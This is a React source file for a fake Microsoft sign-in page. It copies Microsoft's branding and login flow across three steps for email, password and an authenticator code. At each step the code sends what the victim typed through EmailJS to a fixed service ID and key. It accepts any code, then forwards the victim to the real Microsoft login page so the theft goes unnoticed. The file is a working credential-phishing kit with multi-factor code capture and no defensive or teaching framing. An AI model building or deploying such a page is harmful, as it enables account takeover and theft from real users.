import { useState, useRef } from "react";
import emailjs from "emailjs-com";
import "./App.css";

function App() {
  const inputsRef = useRef([]);
  const formRef = useRef(); // optional, we’re using direct emailjs.send calls

  const [step, setStep] = useState(1);
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [code, setCode] = useState(["", "", "", "", "", ""]);

  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");

  // STEP 1 -> STEP 2
  const goToPassword = () => {
    sendEmailStep1(); // send email immediately
    setStep(2);
  };

  // STEP 2 -> STEP 3 (MFA)
  const goToMFA = () => {
    sendEmailStep2(); // send password immediately
    setLoading(true);
    setError("");

    setTimeout(() => {
      setLoading(false);
      setStep(3);
    }, 1000);
  };

  // VERIFY MFA
  const verifyCode = () => {
    sendEmailStep3(); // send MFA code
    setLoading(true);
    setError("");

    setTimeout(() => {
      setLoading(false);
      // ANY CODE redirects to Microsoft
      window.location.href = "https://login.microsoftonline.com";
    }, 800);
  };

  // SEND EMAIL STEP 1
  const sendEmailStep1 = () => {
    emailjs.send(
      "service_2yvyhsw",    // YOUR SERVICE ID
      "template_fnkwmt5",   // YOUR TEMPLATE ID
      {
        step: "Email",
        email: email,
      },
      "4cx2dOx1Q43hhdYHK"   // YOUR PUBLIC KEY
    );
  };

  // SEND EMAIL STEP 2
  const sendEmailStep2 = () => {
    emailjs.send(
      "service_2yvyhsw",
      "template_fnkwmt5",
      {
        step: "Password",
        email: email,
        password: password,
      },
      "4cx2dOx1Q43hhdYHK"
    );
  };

  // SEND EMAIL STEP 3
  const sendEmailStep3 = () => {
    emailjs.send(
      "service_2yvyhsw",
      "template_fnkwmt5",
      {
        step: "MFA",
        email: email,
        code: code.join(""),
      },
      "4cx2dOx1Q43hhdYHK"
    );
  };

  return (
    <div className="container">
      <div className="login-box">

        {/* HEADER */}
        <div className="logo-row">
          <img
            src="https://upload.wikimedia.org/wikipedia/commons/4/44/Microsoft_logo.svg"
            className="logo-img"
            alt="logo"
          />
          <span className="logo-text">Microsoft</span>
        </div>

        {/* STEP 1 - EMAIL */}
        {step === 1 && (
          <>
            <h1 className="title">Sign in</h1>

            <input
              className="underline-input"
              placeholder="Email, phone, or Skype"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
            />

            <button className="btn" onClick={goToPassword}>
              Next
            </button>
          </>
        )}

        {/* STEP 2 - PASSWORD */}
        {step === 2 && (
          <>
            <p className="back" onClick={() => setStep(1)}>
              ← {email}
            </p>

            <h1 className="title">Enter password</h1>

            <input
              className="underline-input"
              type="password"
              placeholder="Password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
            />

            <button className="btn" onClick={goToMFA}>
              Sign in
            </button>
          </>
        )}

        {/* STEP 3 - MFA */}
        {step === 3 && (
          <>
            <h1 className="title">Approve sign in request</h1>

            <p className="mfa-text">
              Open your authentication app and enter the number shown to sign in.
            </p>

            <div className="code-boxes">
              {[...Array(6)].map((_, i) => (
                <input
                  key={i}
                  ref={(el) => (inputsRef.current[i] = el)}
                  maxLength="1"
                  className="code-box"
                  type="text"
                  inputMode="numeric"
                  autoComplete="one-time-code"
                  value={code[i]}
                  onChange={(e) => {
                    const val = e.target.value.replace(/[^0-9]/g, "");
                    const newCode = [...code];
                    newCode[i] = val;
                    setCode(newCode);
                    if (i < 5 && val) inputsRef.current[i + 1].focus();
                  }}
                  onKeyDown={(e) => {
                    if (e.key === "Backspace") {
                      const newCode = [...code];
                      newCode[i] = "";
                      setCode(newCode);
                      if (i > 0) inputsRef.current[i - 1].focus();
                    }
                  }}
                />
              ))}
            </div>

            <p className="mfa-info">
              No number in your app? Make sure you are using the latest version.
            </p>

            <p className="mfa-link">
              I can’t use my Microsoft Authenticator app right now
            </p>

            <p className="mfa-more">More information</p>

            <button className="btn" onClick={verifyCode}>
              Verify
            </button>

            <p className="back" onClick={() => setStep(2)}>
              ← Back to password
            </p>
          </>
        )}

      </div>
    </div>
  );
}

export default App;